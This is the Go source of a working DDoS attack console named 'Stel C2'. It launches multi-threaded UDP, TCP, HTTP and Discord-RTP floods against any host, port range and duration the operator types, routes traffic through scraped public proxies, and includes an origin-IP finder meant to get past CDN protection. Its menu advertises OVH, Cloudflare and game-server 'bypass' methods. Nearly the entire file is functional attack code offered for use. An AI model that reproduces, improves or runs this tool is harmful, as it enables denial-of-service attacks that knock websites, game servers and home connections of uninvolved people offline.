package main

import (
	"bufio"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

type ActiveAttack struct {
	ID        int
	User      string
	Method    string
	Target    string
	Port      string
	Duration  int
	StartTime time.Time
	StopChan  chan bool
}

var (
	purple = "\033[35m"
	reset  = "\033[0m"
	red    = "\033[31m"
	green  = "\033[32m"
	yellow = "\033[33m"
	cyan   = "\033[36m"

	ongoingAttacks = []ActiveAttack{}
	attackMutex    sync.Mutex
	attackCounter  = 1

	userAgents = []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0.3 Mobile/15E148 Safari/604.1",
	}

	proxies []string

	packetsSent uint64
	bytesSent   uint64
	currentPPS  uint64
	currentBPS  uint64
)

func main() {
	rand.Seed(time.Now().UnixNano())
	runtime.GOMAXPROCS(runtime.NumCPU())

	fmt.Printf("%s[*] Stel C2 : Récupération des proxys... %s", purple, reset)
	proxies = fetchProxies()
	fmt.Printf("%s[OK] %d proxys chargés.%s\n", green, len(proxies), reset)

	go startStatsMonitor()

	time.Sleep(1 * time.Second)

	clearScreen()
	printLogo()

	scanner := bufio.NewScanner(os.Stdin)
	for {
		fmt.Printf("%sa8ke@StelC2:~$ %s", purple, reset)
		if !scanner.Scan() {
			break
		}
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			continue
		}

		handleCommand(input)
	}
}

func handleCommand(input string) {
	parts := strings.Fields(input)
	if len(parts) == 0 {
		return
	}
	cmd := strings.ToLower(parts[0])

	switch cmd {
	case "help":
		clearScreen()
		printHelp()
	case "methods":
		clearScreen()
		printMethods()
	case "ongoing":
		clearScreen()
		printOngoing()
	case "resolve":
		if len(parts) >= 2 {
			clearScreen()
			printLogo()
			resolveDomain(parts[1])
		} else {
			fmt.Printf("%s[X] Usage : resolve <domaine.com>%s\n", red, reset)
		}
	case "stop":
		if len(parts) >= 2 {
			id, _ := strconv.Atoi(parts[1])
			stopAttack(id)
		} else {
			fmt.Printf("%s[X] Usage : stop <ID>%s\n", red, reset)
		}
	case "clear":
		clearScreen()
		printLogo()
	case "exit":
		fmt.Printf("%s[!] Déconnexion de Stel C2...%s\n", red, reset)
		os.Exit(0)
	default:
		if len(parts) == 4 {
			method := strings.ToUpper(parts[0])
			host := parts[1]
			portStr := parts[2]
			duration, err := strconv.Atoi(parts[3])

			if err != nil {
				fmt.Printf("%s[X] Erreur : Temps invalide.%s\n", red, reset)
				return
			}

			launchAttack(method, host, portStr, duration)
		} else {
			fmt.Printf("%s[X] Commande inconnue : '%s'. Tape 'help' pour les commandes.%s\n", red, cmd, reset)
		}
	}
}

func launchAttack(method, target string, portStr string, duration int) {
	finalTarget := target
	if !isIP(target) {
		ips, err := net.LookupIP(target)
		if err == nil && len(ips) > 0 {
			finalTarget = ips[0].String()
		}
	}

	stop := make(chan bool)
	attack := ActiveAttack{
		ID:        attackCounter,
		User:      "a8ke",
		Method:    method,
		Target:    target,
		Port:      portStr,
		Duration:  duration,
		StartTime: time.Now(),
		StopChan:  stop,
	}
	attackCounter++

	attackMutex.Lock()
	ongoingAttacks = append(ongoingAttacks, attack)
	attackMutex.Unlock()

	threads := 1000
	if method == "HTTP" {
		threads = 500
	}

	startPort, endPort := 80, 80
	isRange := false
	if strings.Contains(portStr, "-") {
		pParts := strings.Split(portStr, "-")
		if len(pParts) == 2 {
			startPort, _ = strconv.Atoi(pParts[0])
			endPort, _ = strconv.Atoi(pParts[1])
			isRange = true
		}
	} else {
		startPort, _ = strconv.Atoi(portStr)
		endPort = startPort
	}

	for i := 0; i < threads; i++ {
		go func(id int) {
			proxy := ""
			if len(proxies) > 0 {
				proxy = proxies[id%len(proxies)]
			}

			targetPort := startPort
			if isRange && endPort > startPort {
				targetPort = startPort + (id % (endPort - startPort + 1))
			}

			runFloodTask(method, finalTarget, target, proxy, targetPort, 0, stop)
		}(i)
	}

	go func(id int, s chan bool, dur int) {
		select {
		case <-time.After(time.Duration(dur) * time.Second):
			close(s)
		case <-s:
		}
		removeAttack(id)
	}(attack.ID, stop, duration)

	fmt.Printf("%s[+] Attaque lancée sur %s:%s (%s) pour %d secondes.%s\n", green, target, portStr, method, duration, reset)
}

func stopAttack(id int) {
	attackMutex.Lock()
	defer attackMutex.Unlock()
	for _, a := range ongoingAttacks {
		if a.ID == id {
			select {
			case <-a.StopChan:
			default:
				close(a.StopChan)
			}
			fmt.Printf("%s[!] Attaque ID %d arrêtée manuellement.%s\n", yellow, id, reset)
			return
		}
	}
	fmt.Printf("%s[X] ID %d non trouvé.%s\n", red, id, reset)
}

func removeAttack(id int) {
	attackMutex.Lock()
	defer attackMutex.Unlock()
	for i, a := range ongoingAttacks {
		if a.ID == id {
			ongoingAttacks = append(ongoingAttacks[:i], ongoingAttacks[i+1:]...)
			break
		}
	}
}

func runFloodTask(method, targetIP, targetDomain, proxy string, port, delay int, stop chan bool) {
	switch method {
	case "DISCORD":
		discordV2Proc(targetIP, port, delay, stop)
	case "UDP", "DNS", "HOME", "OVH", "GAME", "FTN", "MINECRAFT", "FIVEM":
		udpProc(targetIP, port, delay, stop)
	case "TCP":
		tcpProc(targetIP, port, proxy, delay, stop)
	case "HTTP", "TLS", "BROWSER", "CLOUDFLARE":
		httpProc(targetIP, targetDomain, port, proxy, delay, stop)
	default:
		udpProc(targetIP, port, delay, stop)
	}
}

func discordV2Proc(target string, port int, delay int, stop chan bool) {
	addr, err := net.ResolveUDPAddr("udp", fmt.Sprintf("%s:%d", target, port))
	if err != nil {
		return
	}
	conn, err := net.DialUDP("udp", nil, addr)
	if err != nil {
		return
	}
	defer conn.Close()

	for {
		select {
		case <-stop:
			return
		default:
			packet := make([]byte, 12+rand.Intn(200))
			packet[0] = 0x80 
			packet[1] = 0x78 
			rand.Read(packet[2:])

			n, err := conn.Write(packet)
			if err == nil {
				atomic.AddUint64(&packetsSent, 1)
				atomic.AddUint64(&bytesSent, uint64(n))
			}
			if delay > 0 {
				time.Sleep(time.Duration(delay) * time.Millisecond)
			}
		}
	}
}

func udpProc(target string, port int, delay int, stop chan bool) {
	addr, err := net.ResolveUDPAddr("udp", fmt.Sprintf("%s:%d", target, port))
	if err != nil {
		return
	}
	conn, err := net.DialUDP("udp", nil, addr)
	if err != nil {
		return
	}
	defer conn.Close()

	for {
		select {
		case <-stop:
			return
		default:
			size := 512 + rand.Intn(888)
			packet := make([]byte, size)
			rand.Read(packet)
			n, err := conn.Write(packet)
			if err == nil {
				atomic.AddUint64(&packetsSent, 1)
				atomic.AddUint64(&bytesSent, uint64(n))
			}
			if delay > 0 {
				time.Sleep(time.Duration(delay) * time.Millisecond)
			}
		}
	}
}

func tcpProc(target string, port int, proxy string, delay int, stop chan bool) {
	addr := fmt.Sprintf("%s:%d", target, port)
	for {
		select {
		case <-stop:
			return
		default:
			var conn net.Conn
			var err error
			if proxy != "" {
				conn, err = net.DialTimeout("tcp", proxy, 2*time.Second)
			} else {
				conn, err = net.DialTimeout("tcp", addr, 2*time.Second)
			}
			if err == nil {
				atomic.AddUint64(&packetsSent, 1)
				atomic.AddUint64(&bytesSent, 64)
				conn.Close()
			}
			if delay > 0 {
				time.Sleep(time.Duration(delay) * time.Millisecond)
			}
		}
	}
}

func httpProc(target, domain string, port int, proxy string, delay int, stop chan bool) {
	addr := target
	if domain != "" {
		addr = domain
	}
	targetURL := fmt.Sprintf("http://%s:%d", addr, port)
	if port == 443 {
		targetURL = fmt.Sprintf("https://%s", addr)
	}

	client := &http.Client{Timeout: 5 * time.Second}
	if proxy != "" {
		pURL, err := url.Parse("http://" + proxy)
		if err == nil {
			client.Transport = &http.Transport{Proxy: http.ProxyURL(pURL)}
		}
	}

	for {
		select {
		case <-stop:
			return
		default:
			req, err := http.NewRequest("GET", targetURL, nil)
			if err == nil {
				req.Header.Set("User-Agent", userAgents[rand.Intn(len(userAgents))])
				req.Header.Set("Accept", "*/*")
				resp, err := client.Do(req)
				if err == nil {
					atomic.AddUint64(&packetsSent, 1)
					atomic.AddUint64(&bytesSent, 1024)
					resp.Body.Close()
				}
			}
			if delay > 0 {
				time.Sleep(time.Duration(delay) * time.Millisecond)
			}
		}
	}
}

func printLogo() {
	fmt.Printf("%s", purple)
	fmt.Println("          [ Discord : https://discord.gg/reddom ]")
	fmt.Println("")
	fmt.Println("                               ┏━┓╺┳╸┏━╸╻   ┏━╸┏━┓")
	fmt.Println("                               ┗━┓ ┃ ┣╸ ┃   ┃  ┏━┛")
	fmt.Println("                               ┗━┛ ╹ ┗━╸┗━╸ ┗━╸┗━╸")
	fmt.Println("                 ──────────────────────────────────────────────")
	fmt.Println("                         Welcome back a8ke to Stel C2!")
	fmt.Println("                          Type 'help' to get started.")
	fmt.Println("")
	fmt.Printf("%s", reset)
}

func printHelp() {
	fmt.Printf("%s", purple)
	fmt.Println("                                  ╦ ╦╔═╗╦  ╔═╗")
	fmt.Println("                                  ╠═╣║╣ ║  ╠═╝")
	fmt.Println("                                  ╩ ╩╚═╝╩═╝╩")
	fmt.Println("")
	fmt.Println("       ╔════════════════════════════════════════════════════════════════╗")
	fmt.Println("       ║                       COMMAND REFERENCE                        ║")
	fmt.Println("       ╠════════════════════════════════════════════════════════════════╣")
	fmt.Println("       ║  *  Attack Commands                                            ║")
	fmt.Println("       ║                                                                ║")
	fmt.Println("       ║      <method> <host> <port> <time>       Launch attack         ║")
	fmt.Println("       ║      Example: UDP 1.1.1.1 1000-2000 60                         ║")
	fmt.Println("       ╠════════════════════════════════════════════════════════════════╣")
	fmt.Println("       ║  +  General Commands                                           ║")
	fmt.Println("       ║                                                                ║")
	fmt.Println("       ║      methods               List attack methods                 ║")
	fmt.Println("       ║      ongoing               View active attacks                 ║")
	fmt.Println("       ║      resolve <domain>      Scan subdomains for Origin IP       ║")
	fmt.Println("       ║      stop <ID>             Stop a running attack               ║")
	fmt.Println("       ║      clear                 Clear screen                        ║")
	fmt.Println("       ║      help                  Show this help                      ║")
	fmt.Println("       ║      exit                  Logout                              ║")
	fmt.Println("       ╚════════════════════════════════════════════════════════════════╝")
	fmt.Printf("%s", reset)
}

func printMethods() {
	fmt.Printf("%s", purple)
	fmt.Println("                             ╔╦╗╔═╗╔╦╗╦ ╦╔═╗╔╦╗╔═╗")
	fmt.Println("                             ║║║║╣  ║ ╠═╣║ ║ ║║╚═╗")
	fmt.Println("                             ╩ ╩╚═╝ ╩ ╩ ╩╚═╝═╩╝╚═╝")
	fmt.Println("")
	fmt.Println("  ╔══════════════════════════════════════════════════════════════════════════╗")
	fmt.Println("  ║                         AVAILABLE ATTACK METHODS                         ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Println("  ║                                ⚡ LAYER 4                                ║")
	fmt.Println("  ║  METHOD      DESCRIPTION                     STATUS      VIP             ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Println("  ║  UDP         UDP Flood Attack                ● ONLINE    NO              ║")
	fmt.Println("  ║  TCP         TCP FLOOD Attack                ● ONLINE    NO              ║")
	fmt.Println("  ║  DNS         DNS Attack                      ● ONLINE    NO              ║")
	fmt.Println("  ║  HOME        HOME Attack                     ● ONLINE    NO              ║")
	fmt.Println("  ║  OVH         OVH BYPASS                      ● ONLINE    NO              ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Println("  ║                                🌐 LAYER 7                                ║")
	fmt.Println("  ║  METHOD      DESCRIPTION                     STATUS      VIP             ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Println("  ║  HTTP        A simple http/1.1 methods       ● ONLINE    NO              ║")
	fmt.Println("  ║  TLS         TLS bypass                      ● ONLINE    NO              ║")
	fmt.Println("  ║  BROWSER     Browser UAM                     ● ONLINE    NO              ║")
	fmt.Println("  ║  CLOUDFLARE  CLOUDFLARE Bypass               ● ONLINE    NO              ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Println("  ║                                  🎮 GAME                                 ║")
	fmt.Println("  ║  METHOD      DESCRIPTION                     STATUS      VIP             ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Println("  ║  GAME        GAME Bypass                     ● ONLINE    NO              ║")
	fmt.Println("  ║  FTN         FORTNITE Bypass                 ● ONLINE    NO              ║")
	fmt.Println("  ║  MINECRAFT   MC Bypass                       ● ONLINE    NO              ║")
	fmt.Println("  ║  FIVEM       FIVEM Bypass                    ● ONLINE    NO              ║")
	fmt.Println("  ║  DISCORD     Discord call bypass (RTP)       ● ONLINE    NO              ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Println("  ║  Usage: <method> <host> <port> <time>                                    ║")
	fmt.Println("  ║  ★ YES = VIP method (requires VIP status)                                ║")
	fmt.Println("  ╚══════════════════════════════════════════════════════════════════════════╝")
	fmt.Printf("%s", reset)
}

func printOngoing() {
	attackMutex.Lock()
	defer attackMutex.Unlock()

	fmt.Printf("%s", purple)
	fmt.Println("                              ╔═╗╔╗╔╔═╗╔═╗╦╔╗╔╔═╗")
	fmt.Println("                              ║ ║║║║║ ╦║ ║║║║║║ ╦")
	fmt.Println("                              ╚═╝╝╚╝╚═╝╚═╝╩╝╚╝╚═╝")
	fmt.Println("")
	fmt.Println("  ╔══════════════════════════════════════════════════════════════════════════╗")
	fmt.Println("  ║                              ACTIVE ATTACKS                              ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Println("  ║ USER      HOST            PORT   METHOD    TIME    LEFT     STATUS       ║")
	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")

	if len(ongoingAttacks) == 0 {
		fmt.Println("  ║                               AUCUNE ATTAQUE EN COURS                    ║")
	} else {
		for _, a := range ongoingAttacks {
			elapsed := int(time.Since(a.StartTime).Seconds())
			left := a.Duration - elapsed
			if left < 0 {
				left = 0
			}
			durStr := fmt.Sprintf("%ds", a.Duration)
			leftStr := fmt.Sprintf("%ds", left)
			fmt.Printf("  ║ %-9s %-15s %-6s %-8s %-7s %-8s ● RUNNING    ║\n",
				a.User, a.Target, a.Port, a.Method, durStr, leftStr)
		}
	}

	fmt.Println("  ╠══════════════════════════════════════════════════════════════════════════╣")
	fmt.Printf("  ║ Total Active: %-59d║\n", len(ongoingAttacks))
	fmt.Println("  ╚══════════════════════════════════════════════════════════════════════════╝")

	printPowerStats()
	fmt.Printf("%s", reset)
}

func printPowerStats() {
	mbps := float64(atomic.LoadUint64(&currentBPS)) * 8 / 1024 / 1024
	gbps := mbps / 1024
	pps := atomic.LoadUint64(&currentPPS)

	fmt.Printf("%s  [ MONITORING PERFORMANCE VPS ]\n", cyan)
	fmt.Printf("  » Packets Per Second : %s%d PPS%s\n", yellow, pps, cyan)
	if gbps > 1 {
		fmt.Printf("  » Direct Throughput  : %s%.2f Gbps%s\n", red, gbps, cyan)
	} else {
		fmt.Printf("  » Direct Throughput  : %s%.2f Mbps%s\n", red, mbps, cyan)
	}
	fmt.Printf("%s  ──────────────────────────────────────────────%s\n", cyan, reset)
}

func startStatsMonitor() {
	for {
		p_target := atomic.LoadUint64(&packetsSent)
		b_target := atomic.LoadUint64(&bytesSent)
		time.Sleep(1 * time.Second)
		p_now := atomic.LoadUint64(&packetsSent)
		b_now := atomic.LoadUint64(&bytesSent)

		atomic.StoreUint64(&currentPPS, p_now-p_target)
		atomic.StoreUint64(&currentBPS, b_now-b_target)
	}
}

func fetchProxies() []string {
	url := "https://api.proxyscrape.com/v2/?request=getproxies&protocol=all&timeout=10000&country=all"
	resp, err := http.Get(url)
	if err != nil {
		return []string{}
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	content := strings.ReplaceAll(string(body), "\r\n", "\n")
	content = strings.ReplaceAll(content, "\r", "\n")
	lines := strings.Split(content, "\n")
	var result []string
	for _, l := range lines {
		t := strings.TrimSpace(l)
		if t != "" && strings.Contains(t, ":") {
			result = append(result, t)
		}
	}
	return result
}

func clearScreen() {
	fmt.Print("\033[H\033[2J")
}

func resolveDomain(input string) {
	domain := input
	if isIP(input) {
		fmt.Printf("%s[*] IP détectée, tentative de Reverse DNS...%s\n", purple, reset)
		names, err := net.LookupAddr(input)
		if err == nil && len(names) > 0 {
			domain = strings.TrimSuffix(names[0], ".")
			fmt.Printf("%s[+] Domaine trouvé : %s%s\n", green, domain, reset)
		} else {
			fmt.Printf("%s[!] Impossible de trouver un domaine pour cette IP.%s\n", red, reset)
			return
		}
	}

	subdomains := []string{"direct", "origin", "backend", "dev", "mail", "ftp", "mysql", "db", "panel", "beta", "cpanel", "client", "server"}
	fmt.Printf("%s[*] Recherche des sous-domaines pour : %s%s\n", purple, domain, reset)
	fmt.Println("  ╔═════════════════════════════════════════════════════════╗")
	fmt.Println("  ║ SUBDOMAIN        IP ADDRESS                             ║")
	fmt.Println("  ╠═════════════════════════════════════════════════════════╣")

	ips, _ := net.LookupIP(domain)
	for _, ip := range ips {
		fmt.Printf("  ║ %-16s %-38s ║\n", "main", ip.String())
	}

	mx, _ := net.LookupMX(domain)
	for _, m := range mx {
		ips, _ := net.LookupIP(m.Host)
		for _, ip := range ips {
			fmt.Printf("  ║ %-16s %-38s ║\n", "MX (Mail)", ip.String())
		}
	}

	txt, _ := net.LookupTXT(domain)
	for _, t := range txt {
		if strings.Contains(t, ".") {
			fmt.Printf("  ║ %-16s %-38s ║\n", "TXT Info", "[Check Manually]")
		}
	}

	for _, sub := range subdomains {
		full := sub + "." + domain
		ips, err := net.LookupIP(full)
		if err == nil {
			for _, ip := range ips {
				fmt.Printf("  ║ %-16s %-38s ║\n", sub, ip.String())
			}
		}
	}
	fmt.Println("  ╚═════════════════════════════════════════════════════════╝")
}

func isIP(host string) bool {
	return net.ParseIP(host) != nil
}
